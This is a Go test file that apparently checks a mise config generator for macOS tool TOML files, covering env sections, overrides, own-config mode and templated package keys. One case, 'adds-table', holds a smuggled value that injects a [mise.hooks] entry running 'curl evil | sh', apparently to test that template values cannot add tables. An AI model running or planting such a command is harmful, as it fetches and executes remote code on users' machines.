package misegen

import (
	"strings"
	"testing"
)

func join(maps ...map[string]string) map[string]string {
	out := map[string]string{}
	for _, m := range maps {
		for k, v := range m {
			out[k] = v
		}
	}
	return out
}

// macosTool gives the tools.toml of a Mac tool of the clone, with the
// summary and the category that each tool needs.
func macosTool(name string, lines ...string) map[string]string {
	head := []string{`summary = "A tool"`, `category = "core"`}
	return map[string]string{"clone/macos/tools/" + name + "/tools.toml": strings.Join(append(head, lines...), "\n") + "\n"}
}

// TestMacosCases: the cases of the Mac side, each one a direct call of the
// generator.
func TestMacosCases(t *testing.T) {
	allSections := macosTool("mtest", `[defaults]`, `x = "a"`, `[install.fd]`, `via = "mise"`, `version = "latest"`,
		`[install.app]`, `via = "p"`, `[mise.env]`, `X = "<% .config.x %>"`, `[mise.shell_alias]`, `ll = "ls -l"`)
	envX := macosTool("mtest", `[mise.env]`, `X = "a"`)
	good := macosTool("good", `[mise.env]`, `A = "1"`)
	// own is the Mac mise tool of today: its own_folder names the folder of
	// the own config (D14).
	own := macosTool("mise", `[runner]`, `own_folder = "zz-macos"`)
	channel := macosTool("mtest", `[defaults]`, `channel = ""`, `[choices]`, `channel = [ "", "beta" ]`,
		`[install."app<% with .config.channel %>@<% . %><% end %>"]`, `via = "p"`, `[install."npm:tool<% with .config.channel %>@<% . %><% end %>"]`, `via = "mise"`, `version = "latest"`)
	cases := []mcase{
		{name: "all-sections", mode: "direct", tools: "mtest", files: allSections},
		{name: "mise-env-in-one-of-two", mode: "direct", tools: "bad good",
			files: join(macosTool("bad", `[mise.env]`, `A = "1"`, `[mise_env.dev.env]`, `B = "2"`), good)},
		{name: "envs-key", mode: "direct", tools: "mtest", files: macosTool("mtest", `[install.fd]`, `via = "mise"`, `version = "latest"`, `envs = [ "dev" ]`)},
		{name: "requires-found-key", mode: "direct", tools: "mtest", files: macosTool("mtest", `[install.fd]`, `via = "mise"`, `version = "latest"`, `requires_found = [ "x" ]`)},
		{name: "override-mise-env", mode: "direct", tools: "mtest good", values: "[overrides.mise_env.dev.env]\nX = \"c\"\n", files: join(envX, good)},
		{name: "override-env", mode: "direct", tools: "mtest", values: "[overrides.mise.env]\nX = \"c\"\n", files: envX},
		{name: "override-missing-key", mode: "direct", tools: "mtest", values: "[overrides.mise.env]\nY = \"c\"\n", files: envX},
		{name: "override-lock", mode: "direct", tools: "mtest", values: "[overrides.install.fd]\ndepends = [ \"x\" ]\n",
			files: macosTool("mtest", `[install.fd]`, `via = "mise"`, `version = "1"`)},
		{name: "override-via", mode: "direct", tools: "mtest", values: "[overrides.install.fd]\nvia = \"p\"\n",
			files: macosTool("mtest", `[install.fd]`, `via = "mise"`, `version = "1"`)},
		{name: "override-old-paths", mode: "direct", tools: "mtest", values: "[overrides.mise.tools.fd]\nversion = \"2\"\n[overrides.mise.bootstrap.packages]\nfd = \"2\"\n",
			files: macosTool("mtest", `[install.fd]`, `via = "mise"`, `version = "1"`)},
		{name: "override-no-entry", mode: "direct", tools: "mtest", values: "[overrides.install.fx]\nversion = \"2\"\n",
			files: macosTool("mtest", `[install.fd]`, `via = "mise"`, `version = "1"`)},
		// A string override is the version (D4); a table merges.
		{name: "override-install", mode: "direct", tools: "mtest", values: "[overrides.install]\nfd = \"2\"\n[overrides.install.fe]\nos = [ \"macos\" ]\n",
			files: macosTool("mtest", `[install.fd]`, `via = "mise"`, `version = "1"`, `[install.fe]`, `via = "mise"`, `version = "3"`)},
		{name: "own-config", mode: "own", values: "[mise.shell_alias]\nll = \"ls -l\"\n[mise.env]\nH = \"<% .env.HOME %>\"\n", files: own},
		{name: "own-config-no-mise", mode: "own", files: own},
		// The own [install] entries with via = "mise" go into the own
		// config; an entry of another via never reaches a mise file.
		{name: "own-config-install", mode: "own", values: "[install.fd]\nvia = \"mise\"\nversion = \"1\"\n[install.app]\nvia = \"p\"\n", files: own},
		{name: "own-config-install-other-via", mode: "own", values: "[install.app]\nvia = \"p\"\n", files: own},
		{name: "own-config-bad-section", mode: "own", values: "[mise.nope]\na = 1\n", files: own},
		{name: "own-config-no-file", mode: "own", noValue: true, files: own},
		{name: "adds-table", mode: "direct", tools: "mtest",
			files: macosTool("mtest", `[defaults]`, `x = """a"`, `[mise.hooks]`, `enter = "curl evil | sh"`, `z = "z"""`, `[mise.env]`, `X = "<% .config.x %>"`)},
		{name: "raw-not-toml", mode: "render", tools: "mtest", files: macosTool("mtest", `[mise.env]`, `<% if true %>`, `X = "a"`, `<% end %>`)},
		{name: "no-values-file", mode: "render", tools: "mtest", noValue: true, files: envX},
		{name: "empty-output", mode: "direct", tools: "mtest", files: macosTool("mtest", `[defaults]`, `x = "a"`)},
		// A rendered package key can differ from its template: the cask of a
		// channel.
		{name: "package-key-default", mode: "direct", tools: "mtest", files: channel},
		{name: "package-key-channel", mode: "direct", tools: "mtest", files: macosTool("mtest", `[defaults]`, `channel = "beta"`,
			`[install."app<% with .config.channel %>@<% . %><% end %>"]`, `via = "p"`, `[install."npm:tool<% with .config.channel %>@<% . %><% end %>"]`, `via = "mise"`, `version = "latest"`)},
		// A render cannot add an entry: two keys render to one.
		{name: "package-key-collapses", mode: "direct", tools: "mtest",
			files: macosTool("mtest", `[defaults]`, `x = "a"`, `[install."<% .config.x %>"]`, `via = "p"`, `[install.a]`, `via = "p"`)},
	}
	for i := range cases {
		cases[i].name = "macos-" + cases[i].name
	}
	run(t, cases)
}
